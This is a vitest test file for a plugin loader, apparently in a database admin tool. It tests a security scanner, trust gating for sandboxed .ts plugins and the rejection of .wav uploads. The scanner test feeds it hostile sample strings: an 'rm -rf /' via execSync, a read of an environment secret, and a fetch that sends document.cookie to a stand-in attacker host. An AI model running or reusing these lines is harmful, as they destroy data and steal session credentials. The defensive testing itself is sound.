import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { describe, expect, it } from 'vitest'
import { createServer } from '../bootstrap/app.js'
import type { RuntimeConfig } from '../config/authConfig.js'
import { createAuthSessionCookie } from '@datapro/security'
import { scanPluginCode } from './pluginSecurityScanner.js'

function buildTestConfig(storageDir: string): RuntimeConfig {
  return {
    server: {
      host: '127.0.0.1',
      port: 8080,
    },
    storage: {
      dir: storageDir,
    },
    auth: {
      username: 'root',
      password: '',
      encryptedPassword: false,
      allowNoPassword: true,
      blowfishSecret: 'a'.repeat(64),
      sessionTtlSeconds: 3600,
    },
  }
}

describe('Sandboxed .ts Plugin Loader, Security Scanner & .wav rejection', () => {
  it('blocks malicious code patterns in static scanner', () => {
    const rce = scanPluginCode(
      `import { execSync } from 'child_process'; execSync('rm -rf /');`,
      'evil.ts',
    )
    expect(rce.criticalIssues.length).toBeGreaterThan(0)

    const envSteal = scanPluginCode(
      `const secret = process.env.SECRET_KEY; export default () => secret;`,
      'steal.ts',
    )
    expect(envSteal.criticalIssues.length).toBeGreaterThan(0)

    const xss = scanPluginCode(
      `fetch('https://evil.test/?c=' + document.cookie);`,
      'client.ts',
    )
    expect(xss.criticalIssues.length).toBeGreaterThan(0)

    const clean = scanPluginCode(
      `export default { routes: { 'GET /ping': async () => ({ ok: true }) } }`,
      'clean.ts',
    )
    expect(clean.criticalIssues).toHaveLength(0)
  })

  it('enforces zero-trust approval, compiles & executes hello-db-stats .ts plugin in Worker/VM sandbox, and rejects .wav', async () => {
    const tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'datapro-plugin-test-'))
    const config = buildTestConfig(tempDir)
    const app = createServer({ getConfig: () => config })

    const loginRes = await app.inject({
      method: 'POST',
      url: '/api/v1/auth/login',
      payload: { username: 'root', password: '' },
    })
    expect(loginRes.statusCode).toBe(200)
    const sessionCookie = loginRes.cookies.find(
      (c) => c.name === 'datapro_session',
    )
    const csrfCookie = loginRes.cookies.find((c) => c.name === 'datapro_csrf')
    expect(sessionCookie).toBeDefined()
    expect(csrfCookie).toBeDefined()

    const cookies = {
      datapro_session: sessionCookie!.value,
      datapro_csrf: csrfCookie!.value,
    }
    const headers = {
      'x-csrf-token': csrfCookie!.value,
    }

    // 1. Reject .wav audio uploads explicitly
    const wavRes = await app.inject({
      method: 'POST',
      url: '/api/v1/plugins/music-player/tracks',
      cookies,
      headers,
      payload: {
        filename: 'sample-audio.wav',
        contentBase64: Buffer.from('RIFF....WAVEfmt ').toString('base64'),
      },
    })
    expect(wavRes.statusCode).toBe(400)
    expect(wavRes.json().message).toContain('.wav')

    // 2. Verify community .ts plugin starts untrusted & disabled
    const listBefore = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins',
      cookies,
    })
    expect(listBefore.statusCode).toBe(200)
    const helloBefore = listBefore
      .json()
      .data.find((p: { id: string }) => p.id === 'hello-db-stats')
    expect(helloBefore).toBeDefined()
    expect(helloBefore.trusted).toBe(false)
    expect(helloBefore.enabled).toBe(false)
    expect(helloBefore.security?.safe).toBe(true)

    // 3. Cannot toggle or run untrusted code plugin
    const toggleUntrusted = await app.inject({
      method: 'PATCH',
      url: '/api/v1/plugins/hello-db-stats',
      cookies,
      headers,
      payload: { enabled: true },
    })
    expect(toggleUntrusted.statusCode).toBe(400)

    const runtimeBeforeTrust = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins/runtime/hello-db-stats/summary',
      cookies,
    })
    expect(runtimeBeforeTrust.statusCode).toBe(403)

    const clientBeforeTrust = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins/runtime/hello-db-stats/client.js',
      cookies,
    })
    expect(clientBeforeTrust.statusCode).toBe(403)

    // 4. Explicit Trust & Audit activates plugin -> Worker/VM server.ts + compiled client.js work
    const trustRes = await app.inject({
      method: 'POST',
      url: '/api/v1/plugins/hello-db-stats/trust',
      cookies,
      headers,
    })
    expect(trustRes.statusCode).toBe(200)
    expect(trustRes.json().data.trusted).toBe(true)
    expect(trustRes.json().data.enabled).toBe(true)

    const summaryRes = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins/runtime/hello-db-stats/summary',
      cookies,
    })
    expect(summaryRes.statusCode).toBe(200)
    expect(summaryRes.json().data.pluginId).toBe('hello-db-stats')
    expect(summaryRes.json().data.hits).toBe(1)

    const clientBundleRes = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins/runtime/hello-db-stats/client.js',
      cookies,
    })
    expect(clientBundleRes.statusCode).toBe(200)
    expect(clientBundleRes.headers['content-type']).toContain('javascript')
    expect(clientBundleRes.body).toContain('DataProPlugin')

    const erdRuntimeRes = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins/runtime/erd-pro-exporter/overview',
      cookies,
    })
    expect(erdRuntimeRes.statusCode).toBe(200)
    expect(erdRuntimeRes.json().data).toHaveProperty('totalConnections')

    const erdClientRes = await app.inject({
      method: 'GET',
      url: '/api/v1/plugins/runtime/erd-pro-exporter/client.js',
      cookies,
    })
    expect(erdClientRes.statusCode).toBe(200)
    expect(erdClientRes.body).toContain('ERD & Schema Visualizer')

    await app.close()
    fs.rmSync(tempDir, { recursive: true, force: true })
  })
})

void createAuthSessionCookie
